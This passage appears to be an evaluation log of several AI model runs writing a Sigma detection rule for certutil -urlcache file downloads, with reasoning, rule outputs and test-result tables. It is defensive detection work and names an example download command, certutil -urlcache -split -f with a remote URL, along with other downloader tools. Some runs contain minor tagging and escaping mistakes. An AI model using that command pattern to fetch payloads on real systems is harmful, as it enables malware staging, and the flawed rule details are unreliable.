    selection_url:
        CommandLine|contains:
            - 'http://'
            - 'https://'
            - 'ftp://'
    condition: selection_certutil and selection_urlcache and selection_url
falsepositives:
  - Legitimate administrative use of certutil to fetch files (e.g., CRL/AIA fetches, software updates)
  - Certificate chain retrieval by scripts or installers
level: medium
```

Note: `-urlcache` also used for CRL retrieval which is legit — that's a false positive. Also could add filter for `-encode`/`-decode`? Actually -urlcache with -encode also downloads. Let's include a filter for known benign paths? Maybe add filter section for `-verify`? Hmm.

Also note MITRE: T1105 (Ingress Tool Transfer) is the main one; also T1140 (Deobfuscation/Decode) when -decode used; T1104? Let's tag attack.t1105 and attack.t1140 maybe. Also certutil download could be initial staging. I'll tag ingress tool transfer primarily, plus t1140 for decode.

Note about `condition` with lists: In Sigma, when a detection key has a list of dicts, it's OR. Fine.

Also careful: `CommandLine|contains` with multiple values is OR. Good.

Maybe add a "selection_split_f" to be more specific but keep it broad — the prompt says detect certutil abused to download files e.g. `-urlcache -split -f http...`. I'll include a broad selection and a filter for benign CRL fetches? Actually CRL fetches also use -urlcache. Let me add a filter for common benign: `CommandLine|contains: '-urlcache -f -split'`? That's the malicious pattern. Hmm.

I'll structure: selection_certutil_img, selection_urlcache, selection_remote_url, and filter for certutil run from system32 with... eh. Keep it simpler but add an optional filter for `-encode`? No, -encode also downloads.

I'll add a `filter_benign` maybe commented out. Better: include filter for `CommandLine|contains: 'MicrosoftCertEnroll'`? Not real. Let me just include falsepositives text.

Also mention fields: `Image`, `OriginalFileName`, `CommandLine`, `ParentImage`. Maybe add optional parent process check? Not needed.

Also could add a second detection for `certutil -urlcache` with `-decode`? That's covered by -urlcache.

I'll also add `detection` with `selection_cli_split_f` variant to catch cases where the URL scheme is missing (e.g., `-urlcache -split -f example.com/file.exe`)? Actually certutil requires URL. Some use `-urlcache` without scheme? It typically needs http://. I'll keep the URL selection but also allow `-split` + `-f` combination as alternative. Let me do:

```yaml
    selection_download:
        CommandLine|contains|all:
            - '-urlcache'
            - '-split'
        CommandLine|contains:
            - 'http'
```

Hmm, mixing keys in same selection = AND. That works: selection_download requires -urlcache and -split and http. But then a certutil -urlcache -f http (without -split) is missed. The prompt example includes -split. I'd rather be broad: -urlcache plus a URL-ish string.

Let me write final rule with:
- selection_img (Image|endswith or OriginalFileName)
- selection_urlcache (CommandLine|contains '-urlcache')
- selection_remote (CommandLine|contains 'http://' 'https://' 'ftp://' or `|contains|all: '-split'` etc.)

Simplify: selection_remote: CommandLine|contains: ['http://', 'https://', 'ftp://', '\\\\']  — UNC path download? certutil -urlcache can use file:// or UNC.

Add filter for benign: certutil used by Windows for CRL/AIA: often `certutil -urlcache -f -split http://...crl`. Hard to filter. I'll include a filter for `certutil.exe` invoked with `-generate`? no.

I'll include filter_known_fp for common enterprise paths? Eh — maybe filter for `CommandLine|contains: '-urlcache -ping'`? Not real.

I'll add a commented-out filter example and note in falsepositives.

Also add `date`, `modified`, `references`, `author`, `tags`. Provide notes after the code block about tuning. Keep one code block as requested.

Let me pick a UUID: `f0f1e2d3-...` Let's use something plausible: `9c9f4b8e-2f1b-4f5a-9d3c-6a1b7e5d8c42`.

Level: medium (or low-medium). I'll use medium.

Status: stable? Many would say "stable" or "test". I'll use "stable".

Write the rule.

Also note the `-urlcache` variants: `certutil -URLCache` case-insensitivity — Sigma's contains is case-insensitive by default? Sigma `contains` modifier is case-insensitive in most backends (Elastic/Splunk query with case-insensitive matching). Actually Splunk `*value*` is case-insensitive by default; Elastic wildcard is case-sensitive unless lowercase normalization. Mention in notes: use `|contains` and note case-insensitivity caveat.

Let me produce final answer with brief explanation plus the YAML block. The user asked for one code block; I'll add short notes outside it.

Also maybe include a secondary detection for certutil -decode / -ping? Keep focus.

Final YAML:

```yaml
title: Certutil URLCache File Download
id: 9c9f4b8e-2f1b-4f5a-9d3c-6a1b7e5d8c42
status: stable
description: >
  Detects certutil.exe being used to download a file from a remote location via the
  -urlcache switch, most commonly seen as "certutil -urlcache -split -f http://... ".
  certutil is a Windows certificate utility that is frequently abused as a LOLBin to
  fetch/stage second-stage payloads, decode base64 blobs, and bypass application
  allow-listing / network proxies.
references:
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
  - https://attack.mitre.org/techniques/T1105/
author: Detection Engineering (example)
date: 2024-06-01
modified: 2024-06-01
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.defense_evasion
  - attack.t1140
  - car.2021-04-002  # maybe not
logsource:
  category: process_creation
  product: windows
  # service: winlogbeat  (or defender / sysmon)
detection:
  selection_certutil:
      - Image|endswith: '\certutil.exe'
      - OriginalFileName: 'CertUtil.exe'
  selection_urlcache:
      CommandLine|contains: '-urlcache'
  selection_remote_source:
      CommandLine|contains:
          - 'http://'
          - 'https://'
          - 'ftp://'
          - 'file://'
  filter_benign_crl:
      CommandLine|contains:
          - '.crt'
          - '.p7b'
          - '.pfx'
      ...
```

Hmm, filter with `all` of something. Let me make filter: `CommandLine|endswith: '.crl'`? Not reliable. I'll do a filter that requires the command line to also contain `-verify`? Actually `certutil -urlcache -f http://... file.crl` then `certutil -verify`. 

Simplest useful filter: exclude when the downloaded artifact is a certificate/CA bundle:

```yaml
  filter_cert_artifacts:
      CommandLine|endswith:
          - '.crl'
          - '.cer'
          - '.crt'
          - '.p7b'
          - '.sst'
```

That's reasonable and reduces FP from CRL/AIA fetches. But note that if the command line has trailing args, endswith may fail. Fine — document it.

Also add `filter_system32_parent`? no.

condition: `selection_certutil and selection_urlcache and selection_remote_source and not filter_cert_artifacts`

falsepositives:
- Windows/AD certificate services fetching CRLs, AIA/OCSP...
- Third-party installers/updaters using certutil to download certificate chains
- Software distribution scripts

level: medium (low if you keep the filter).

Also add optional `selection_parent` note.

Also note that in Sysmon/Elastic, Image field mapping. Good.

I'll also mention in notes: add `ParentImage` correlation for higher fidelity, and a companion rule for `certutil -decode` (T1140 / T1027).

Let's write it out.
````

</details>

Output:

````markdown
## Sigma rule

```yaml
title: Certutil URLCache Remote File Download
id: 9c9f4b8e-2f1b-4f5a-9d3c-6a1b7e5d8c42
status: stable
description: >
  Detects certutil.exe being abused to download a file from a remote location using the
  -urlcache switch, most commonly observed as
  "certutil.exe -urlcache -split -f http://host/path/file.exe %TEMP%\file.exe".
  certutil.exe is a signed Microsoft certificate utility that is frequently used as a
  LOLBin to fetch and stage second-stage payloads, decode base64 blobs, and blend into
  normal administrative activity (or bypass application control / egress proxying).
references:
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
  - https://attack.mitre.org/techniques/T1105/
  - https://attack.mitre.org/techniques/T1140/
author: Detection Engineering (example rule)
date: 2024-06-01
modified: 2024-06-01
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.defense_evasion
  - attack.t1140
logsource:
  category: process_creation
  product: windows
  # service: sysmon        # EventID 1
  # service: defender      # Defender for Endpoint
  # service: winlogbeat    # windows event_log provider
detection:
  selection_certutil_image:
      # Match the binary by path OR by PE metadata (handles renamed copies)
      - Image|endswith: '\certutil.exe'
      - OriginalFileName: 'CertUtil.exe'
  selection_urlcache:
      CommandLine|contains: '-urlcache'
  selection_remote_source:
      CommandLine|contains:
          - 'http://'
          - 'https://'
          - 'ftp://'
          - 'file://'
  filter_cert_artifacts:
      # Reduce noise from CRL / AIA / certificate-chain retrieval by the OS and installers
      CommandLine|endswith:
          - '.crl'
          - '.cer'
          - '.crt'
          - '.p7b'
          - '.pfx'
          - '.sst'
  condition: selection_certutil_image and selection_urlcache and selection_remote_source and not filter_cert_artifacts
falsepositives:
  - Windows certificate services and AD CS fetching CRLs, AIA/SST and certificate chains
  - Third-party installers, updaters and PKI scripts calling certutil to retrieve certificates
  - Administrative troubleshooting / manual file retrieval by helpdesk or sysadmins
  - Software distribution or patch tooling that reuses certutil as a generic downloader
level: medium
```

## Tuning notes

- **Fidelity knobs:** add `CommandLine|contains|all: ['-urlcache', '-split']` (or a `selection_split_f` block requiring both `-split` and `-f`) if you only want the classic payload-staging form; drop `filter_cert_artifacts` if you want maximum coverage of every `-urlcache` invocation.
- **Case sensitivity:** `|contains` is case-insensitive in Splunk/Elastic (with the usual lowercase normalization), which matters because attackers write `-URLCache`, `-UrlCache`, etc.
- **Context enrichment:** correlate on `ParentImage`/`ParentCommandLine` — `wscript.exe`, `excel.exe`, `winword.exe`, `mshta.exe`, `powershell.exe`, or `cmd.exe` spawned from a browser/server process raises the level to `high`.
- **Companion rules worth writing:** `certutil -decode` (base64 payload drop, T1140/T1027), `certutil -ping`/`-urlcache` DNS-only egress beacons, and a generic "LOLBin downloader" rule covering `bitsadmin`, `mshta`, `powershell Invoke-WebRequest`, `curl.exe`.
- **Field mapping:** if your pipeline doesn't populate `OriginalFileName`, drop that clause and rely on `Image|endswith` plus a `TargetFilename`/`CommandLine` output-path check (e.g. writes into `\AppData\`, `\Temp\`, `\Public\`).
````

Test cases (6/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `parses` | ✅ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…- attack.t1140 logsource:   category: process_creation   product: windows   # service: sysmon…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…title: Certutil URLCache Remote File Download id: 9c9f4…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…title: Certutil URLCache Remote File Download id: 9c9f4b8e-2f1b-…` | ✅ |
| 5 | `condition` | `condition: line` | `…- '.pfx'           - '.sst'   condition: selection_certutil_image and selection_urlcache and selection_remote_source and not filter_cert_artifacts falsepositiv` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…//attack.mitre.org/techniques/T1105/   - https://attack.mitre.org/technique…` | ✅ |

</details>

<details><summary>effort off · run 0 · **score 1.00** (all) · 338 tokens · 3.3s</summary>

Output:

````markdown
```yaml
title: Certutil Download via URLCache
id: 8a3f1c2d-4e5b-6f7a-8b9c-0d1e2f3a4b5c
status: stable
description: >
  Detects certutil.exe being used to download files using the -urlcache flag,
  a common living-off-the-land technique for retrieving payloads from remote servers.
references:
  - https://attack.mitre.org/techniques/T1105/
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
author: Detection Engineering
date: 2024-01-15
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.defense_evasion
  - attack.t1140
logsource:
  category: process_creation
  product: windows
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains|all:
      - '-urlcache'
      - '-split'
      - '-f'
    CommandLine|contains:
      - 'http://'
      - 'https://'
      - 'ftp://'
  condition: selection_img and selection_cli
falsepositives:
  - Legitimate certificate management operations using certutil
  - Administrative scripts downloading certificates or CRLs
level: medium
```
````

Test cases (6/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `parses` | ✅ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…- attack.t1140 logsource:   category: process_creation   product: windows detection:   selecti…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…title: Certutil Download via URLCache id: 8a3f1c2d-4e5b…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…title: Certutil Download via URLCache id: 8a3f1c2d-4e5b-6f7a-8b9c-0d1e2f3a4b5…` | ✅ |
| 5 | `condition` | `condition: line` | `…'https://'       - 'ftp://'   condition: selection_img and selection_cli falsepositives:   - Legitimate certific…` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…//attack.mitre.org/techniques/T1105/   - https://lolbas-project.github.io/l…` | ✅ |

</details>

<details><summary>effort off · run 1 · **score 1.00** (all) · 757 tokens · 7.49s</summary>

Output:

````markdown
```yaml
title: Certutil Download via URLCache
id: 8b3a4f2e-1c5d-4e7a-9b6f-0d2e3f4a5b6c
status: stable
description: >
  Detects certutil.exe being used to download files from a remote URL using the
  -urlcache, -split, and -f flags. This is a common technique employed by
  adversaries to retrieve payloads, second-stage binaries, or scripts from
  C2 infrastructure while blending into normal administrative activity.
references:
  - https://attack.mitre.org/techniques/T1105/
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
author: Detection Engineering Team
date: 2025-01-15
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.ingress_tool_transfer
  - attack.t1197
  - attack.defense_evasion
  - attack.t1140
logsource:
  category: process_creation
  product: windows
detection:
  selection_image:
    Image|endswith: '\\certutil.exe'
  selection_urlcache:
    CommandLine|contains|all:
      - '-urlcache'
  selection_flags:
    CommandLine|contains:
      - '-split'
      - '-f'
  selection_protocol:
    CommandLine|contains:
      - 'http://'
      - 'https://'
      - 'ftp://'
  condition: selection_image and selection_urlcache and (selection_flags or selection_protocol)
falsepositives:
  - Legitimate administrators or scripts using certutil to download or cache files
    (e.g., CRL/OCSP retrieval, software update mechanisms, or custom deployment
    tooling).
  - Third-party installers that invoke certutil for file transfer operations.
level: medium
```

**Key design decisions explained:**

- **`selection_image`** — Anchors detection on `certutil.exe` specifically via the `Image` field to avoid false hits from other processes.
- **`selection_urlcache`** — The `-urlcache` flag is the strongest signal that certutil is being used as a download tool; it is rarely used in non-download contexts.
- **`selection_flags` / `selection_protocol`** — Either the presence of `-split`/`-f` **or** a URL protocol (`http://`, `https://`, `ftp://`) satisfies the second clause, giving flexibility to catch variations in command-line syntax while keeping precision high.
- **`condition`** — Requires the image match **and** `-urlcache` **and** at least one corroborating indicator (flags or protocol), reducing false positives from certutil invocations that don't involve downloads (e.g., `-dump`, `-verify`, `-decode`).
- **MITRE mapping** — Covers **T1105** (Ingress Tool Transfer) as the primary technique, **T1197** (BITS Jobs / file transfer), and **T1140** (Deobfuscation/decode) since certutil is also frequently used to decode base64 payloads after download.
- **Level: medium** — Certutil is a signed Microsoft binary with legitimate administrative use, so this rule benefits from tuning (e.g., adding parent-process filters or known-good command-line exclusions) before promotion to `high`.
````

Test cases (6/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `parses` | ✅ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…- attack.t1140 logsource:   category: process_creation   product: windows detection:   selecti…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…title: Certutil Download via URLCache id: 8b3a4f2e-1c5d…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…title: Certutil Download via URLCache id: 8b3a4f2e-1c5d-4e7a-9b6f-0d2e3f4a5b6…` | ✅ |
| 5 | `condition` | `condition: line` | `…'https://'       - 'ftp://'   condition: selection_image and selection_urlcache and (selection_flags or selection_protocol) falsepositives:   - Legitimate admi` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…//attack.mitre.org/techniques/T1105/   - https://lolbas-project.github.io/l…` | ✅ |

</details>

